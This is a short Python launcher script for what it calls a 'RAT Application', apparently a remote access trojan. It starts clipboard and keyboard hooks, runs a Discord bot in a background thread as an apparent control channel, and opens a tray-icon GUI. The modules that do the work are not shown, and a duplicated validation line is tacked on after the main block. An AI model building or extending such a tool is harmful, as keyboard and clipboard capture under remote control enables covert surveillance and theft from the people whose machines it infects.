import threading
import sys
import os

# Ensure src is in python path if needed (though running from root usually suffices)
sys.path.append(os.path.join(os.path.dirname(__file__), "src"))

from src.config import settings
from src.core import clipboard
from src.bot import client
from src.gui import app

def main():
    print("Starting RAT Application...")
    
    # Validate Configuration
    try:
        settings.validate()
        print(f"Configuration Loaded. Token starts with: {settings.DISCORD_TOKEN[:5]}...")
    except ValueError as e:
        print(f"Configuration Error: {e}")
        print("Please check your .env file.")
        return

    # Initialize Clipboard/Keyboard Hooks
    clipboard.initialize_hooks()
    
    # Start Discord Bot in Background Thread
    bot_thread = threading.Thread(target=client.run_bot, daemon=True)
    bot_thread.start()
    print("Discord Bot thread started.")

    # Start GUI (Blocking)
    print("Starting GUI/Tray Icon...")
    try:
        app.start_gui()
    except KeyboardInterrupt:
        print("\nStopping...")
        os._exit(0)

if __name__ == "__main__":
    main()

settings.validate()
print(f"Configuration Loaded. Token starts with: {settings.DISCORD_TOKEN[:5]}...")
